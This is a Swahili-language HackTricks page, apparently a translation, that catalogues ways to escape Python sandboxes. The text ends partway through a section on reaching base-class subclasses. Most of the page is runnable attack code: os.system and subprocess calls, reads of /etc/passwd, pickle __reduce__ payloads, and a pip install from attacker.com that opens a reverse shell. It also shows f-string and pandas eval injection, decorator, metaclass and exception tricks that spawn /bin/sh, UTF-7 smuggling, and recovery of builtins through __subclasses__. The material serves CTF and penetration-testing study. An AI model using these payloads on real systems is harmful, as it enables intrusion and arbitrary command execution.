# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>Kukwepa sandbox za Python

{{#include ../../../banners/hacktricks-training.md}}

Hizi ni mbinu kadhaa za kukwepa ulinzi wa sandbox ya Python na kutekeleza amri zozote.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>Maktaba za Utekelezaji wa Amri

Jambo la kwanza unalohitaji kujua ni kama unaweza kutekeleza msimbo moja kwa moja kwa kutumia maktaba ambayo tayari imeingizwa, au kama unaweza kuingiza maktaba yoyote kati ya hizi:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

Kumbuka kwamba vitendaji vya _**open**_ na _**read**_ vinaweza kusaidia **kusoma faili** ndani ya sandbox ya Python na **kuandika msimbo fulani** ambao unaweza **kutekeleza** ili **kukwepa** sandbox.

> [!CAUTION] > Kitendaji cha **Python2 input()** huruhusu kutekeleza msimbo wa Python kabla ya programu kuanguka.

Python hujaribu **kupakia maktaba kutoka kwenye saraka ya sasa kwanza** (amri ifuatayo itaonyesha Python inapopakia moduli kutoka): `python3 -c 'import sys; print(sys.path)'`

![Kukwepa sandbox za Python - Maktaba za Utekelezaji wa Amri: Python hujaribu kupakia maktaba kutoka kwenye saraka ya sasa kwanza (amri ifuatayo itaonyesha Python inapopakia moduli kutoka...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>Kukwepa sandbox ya pickle kwa kutumia vifurushi chaguomsingi vilivyosakinishwa vya Python

### <span class="translation-source-anchor" id="default-packages"></span>Vifurushi chaguomsingi

Unaweza kupata **orodha ya vifurushi vilivyosakinishwa awali** hapa: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
Kumbuka kuwa ukitumia pickle unaweza kufanya mazingira ya Python **yaingize maktaba zozote** zilizosakinishwa kwenye mfumo.\
Kwa mfano, pickle ifuatayo, inapopakiwa, itaingiza maktaba ya pip ili kuitumia:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

Kwa maelezo zaidi kuhusu jinsi pickle inavyofanya kazi, angalia hapa: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Kifurushi cha Pip

Mbinu iliyoshirikiwa na **@isHaacK**

Ikiwa unaweza kufikia `pip` au `pip.main()`, unaweza kusakinisha kifurushi chochote na kupata shell ya kurudi kwa kuita:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

Unaweza kupakua kifurushi cha kuunda shell ya kurudi hapa. Tafadhali kumbuka kuwa kabla ya kukitumia unapaswa **kukifungua kutoka kwenye faili iliyobanwa, kubadilisha `setup.py`, na kuweka IP yako kwa ajili ya shell ya kurudi**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> Kifurushi hiki kinaitwa `Reverse`. Hata hivyo, kiliundwa mahsusi ili unapotoka kwenye shell ya kurudi, usakinishaji uliosalia ushindwe; kwa hivyo **hakuna kifurushi kingine cha Python kitakachosalia kimesakinishwa kwenye seva** unapoondoka.

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>Jaribio la kutathmini usemi wa Python

Wakati ingizo linaonekana kutathminiwa kama usemi wa Python, mwito usio na madhara wa `str()` unaweza kusaidia kuthibitisha kuwa matokeo yanatekelezwa badala ya kuakisiwa kama yalivyo. Rekebisha alama za nukuu zinazozunguka ili zilingane na muktadha wa uingizaji:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

Usichukulie jaribio hili pekee kuwa uthibitisho kwamba kauli zozote au amri za mfumo wa uendeshaji zinaweza kutekelezwa; sehemu inayopokea ingizo inaweza kuruhusu lugha ya usemi yenye vizuizi pekee.

Sehemu zinazohusiana za kuingilia kwenye wavuti: [uingizaji wa templeti upande wa seva](../../../pentesting-web/ssti-server-side-template-injection/README.md) na [uondoshaji wa ujanibishaji](../../../pentesting-web/deserialization/README.md).

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Kutathmini msimbo wa Python

> [!WARNING]
> Kumbuka kwamba exec inaruhusu tungo za mistari mingi na ";", lakini eval hairuhusu (angalia opereta walrus)

Ikiwa vibambo fulani vimepigwa marufuku, unaweza kutumia uwakilishaji wa **hex/octal/B64** ili **kukwepa** kizuizi:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>Sehemu za kuingizia za kutathmini upya F-string

Hitilafu nyingine tofauti lakini ya kawaida sana ni **kuingiza data inayodhibitiwa na mshambuliaji kwenye tungo, kisha kutathmini tungo hiyo kama f-string**. Hii **siyo** Jinja/SSTI; mkalimani wa Python mwenyewe hutekeleza chochote kilichowekwa ndani ya `{...}` wakati wa hatua ya pili ya tathmini:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

Kwa hivyo, ikiwa mabano ya curly, alama za kunukuu, nukta, mistari ya chini na mabano ya kawaida yanaruhusiwa, payload kama ifuatayo kwa kawaida huwezesha utekelezaji wa amri:

```python
{__import__("os").popen("id").read()}
```

Ikiwa nafasi au vibambo maalum vya shell vimechujwa, funga amri kwenye Base64 na uisimbue ndani ya usemi:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

Miundo muhimu ya kutafuta:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- Msimbo unaounda kiolezo kwa kutumia data ya mtumiaji kisha kuita `eval`, `exec`, au `compile` kwenye tungo iliyoundwa upya
- Vishughulikiaji vya XML/JSON vinavyothibitisha vibambo kwa regex lakini bado vinaruhusu `{}` na alama za kunukuu

Ikiwa sehemu ya kuingizia iko nyuma ya endpoint ya Flask inayochanganua XML/baiti ghafi kutoka `request.data`, kumbuka kuwa `curl -d` hutumia `application/x-www-form-urlencoded` kama chaguo-msingi, jambo linaloweza kufanya `request.data` kuwa tupu. Badala yake, tumia aina ya maudhui **isiyo ya fomu** :

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>Maktaba nyingine zinazoruhusu kutathmini msimbo wa Python

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

Tazama pia namna ya kukwepa evaluator ya sandbox katika jenereta za PDF iliyotokea ulimwenguni halisi:

- Tathmini ya usemi wa mabano matatu ya ReportLab/xhtml2pdf [[[...]]] → RCE (CVE-2023-33733). Inatumia vibaya rl_safe_eval kufikia function.__globals__ na os.system kupitia sifa zilizotathminiwa (kwa mfano, rangi ya fonti), na kurejesha thamani halali ili uwasilishaji uendelee bila hitilafu.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>Waendeshaji na mbinu fupi

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>Ulinganishaji wa muundo wa kimuundo kama usomaji fiche wa sifa

Katika Python 3.10+, muundo wa darasa hukagua kwanza `isinstance(subject, Class)`. Kwa muundo wa nafasi, Python hupanga nafasi kupitia `Class.__match_args__` na kusoma sifa hizo kutoka kwa subject ndani ya mfumo wenyewe.<sup>[[18]](#references)</sup>

Kichujio cha AST kinachokataa tu usomaji wa `ast.Attribute` au miito ya `getattr()` kinaweza kukosa njia hii ya `ast.MatchClass`. Hili linahitaji `match/case` kuruhusiwa na darasa linalolingana ambalo `__match_args__` inaweza kubadilishwa; si njia ya kukwepa ikiwa kitu kinachokaguliwa kimefungwa kwenye proxy inayotekeleza kizuizi hicho hicho.<sup>[[17]](#references)</sup>

Kwa mfano, `namedtuple()` inaweza kutoa darasa linaloweza kubadilishwa hata wakati builtins zilizo wazi hazina `__build_class__`. Ikiwa tungo halisi za dunder zimechujwa, jenga jina hilo wakati wa utekelezaji. Muundo ulio hapa chini hupata `__reduce_ex__` bila kuisoma kupitia sintaksia ya sifa iliyowasilishwa; katika sandbox iliyoripotiwa, itifaki ya 4 ilitoa chaguo za kukokotoa halisi za Python `copyreg.__newobj__` kama kipengele cha kwanza cha kichocheo cha ujenzi upya.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

Muundo wa pili wa darasa lazima ulingane na chaguo hilo halisi la kukokotoa kabla ya kusoma `__globals__`. Nafasi ya `_safe_type()` iliyoripotiwa ilirejesha **proksi inayoweza kubadilishwa ya aina ya function** badala ya `type(lambda: None)`, ambayo hata hivyo ilifaulu ukaguzi wa mfano wa function. Ni kutokana tu na tabia hiyo isiyo salama ya proksi ndipo mwendelezo ufuatao unaweza kufichua kamusi asili ya `__builtins__` na ingizo lake la `__import__`; aina halisi ya function isiyoweza kubadilishwa haiwezi kurekebishwa kwa njia hii. Tazama [urejeshaji wa builtins](#builtins) kwa mbinu za baadaye za uingizaji na utekelezaji wa amri.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>Kukwepa ulinzi kwa kutumia usimbaji (UTF-7)

Katika [**makala haya ya kiufundi**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy), UFT-7 inatumika kupakia na kutekeleza msimbo wowote wa python ndani ya sandbox inayoonekana:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

Inawezekana pia kuikwepa kwa kutumia usimbaji mwingine, kwa mfano `raw_unicode_escape` na `unicode_escape`.

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>Utekelezaji wa Python bila miito ya kazi

Ikiwa uko ndani ya jela ya python ambayo **haikuruhusu kufanya miito ya kazi**, bado kuna baadhi ya njia za **kutekeleza functions na msimbo wowote** na **amri**.

### <span class="translation-source-anchor" id="rce-with-decorators"></span>RCE kwa kutumia [decorators](https://docs.python.org/3/glossary.html#term-decorator)

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>RCE kwa kuunda vitu na kufanya overload

Ikiwa unaweza **kutangaza class** na **kuunda kitu** cha class hiyo, unaweza **kuandika/kubadilisha methods mbalimbali** zinazoweza **kuanzishwa** **bila** **kuhitaji kuziita moja kwa moja**.

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>RCE kwa kutumia classes maalum

Unaweza kurekebisha baadhi ya **methods za class** (_kwa kubadilisha methods zilizopo za class au kuunda class mpya_) ili **zitekeleze msimbo wowote** zinapo**anzishwa** , bila kuziita moja kwa moja.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>Kuunda vitu kwa kutumia [metaclasses](https://docs.python.org/3/reference/datamodel.html#metaclasses)

Jambo kuu linalowezeshwa na metaclasses ni **kutengeneza mfano wa class bila kuita constructor** moja kwa moja, kwa kuunda class mpya yenye class lengwa kama metaclass.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>Kuunda vitu kwa kutumia exceptions

Wakati **exception inapotokea** , kitu cha **Exception** **huundwa** bila wewe kuhitaji kuita constructor moja kwa moja (mbinu kutoka kwa [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>RCE zaidi

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>Kusoma faili kwa kutumia help na license za builtins

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>Zilizojengewa ndani

- [**Functions za builtins katika python2**](https://docs.python.org/2/library/functions.html)
- [**Functions za builtins katika python3**](https://docs.python.org/3/library/functions.html)

Ikiwa unaweza kufikia kifaa cha **`__builtins__`** , unaweza kuingiza maktaba (kumbuka kuwa hapa unaweza pia kutumia uwakilishi mwingine wa mfuatano ulioonyeshwa katika sehemu iliyotangulia):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>Bila Builtins

Usipokuwa na `__builtins__`, hutaweza kuingiza chochote wala kusoma au kuandika faili, kwa kuwa **vitendaji vyote vya kimataifa** (kama vile `open`, `import`, `print`...) **havijapakiwa**.\
Hata hivyo, **kwa chaguomsingi Python huingiza moduli nyingi kwenye kumbukumbu**. Moduli hizi zinaweza kuonekana hazina madhara, lakini baadhi yake **pia huingiza utendaji hatari** ndani yake unaoweza kufikiwa ili kupata hata **utekelezaji wa msimbo holela**.<sup>[[4]](#references)[[5]](#references)</sup>

Katika mifano ifuatayo unaweza kuona jinsi ya **kutumia vibaya** baadhi ya moduli hizi "**zisizo na madhara**" zilizopakiwa ili **kufikia** **utendaji** **hatari** ndani yake.

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**Hapa chini kuna chaguo la kukokotoa kubwa zaidi**](#recursive-search-of-builtins-globals) la kutafuta makumi/**mamia** ya **maeneo** ambamo unaweza kupata **builtins**.

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python2 na Python3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>Payload za Builtins

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>Globals na locals

Kukagua **`globals`** na **`locals`** ni njia nzuri ya kujua unachoweza kufikia.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**Hapa chini kuna chaguo la kukokotoa kubwa zaidi**](#recursive-search-of-builtins-globals) la kutafuta makumi/**mamia** ya **maeneo** ambamo unaweza kupata **globals**.

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>Kutambua Utekelezaji Holela

Hapa ninataka kueleza jinsi ya kutambua kwa urahisi **utendaji hatari zaidi uliopakiwa** na kupendekeza mbinu za unyonyaji zinazotegemeka zaidi.

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>Kufikia subclasses kwa kutumia njia za kukwepa

Mojawapo ya sehemu nyeti zaidi za mbinu hii ni kuweza **kufikia subclasses za msingi**. Katika mifano iliyotangulia hili lilifanywa kwa kutumia `''.__class__.__base__.__subclasses__()`, lakini kuna **njia nyingine zinazowezekana**:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

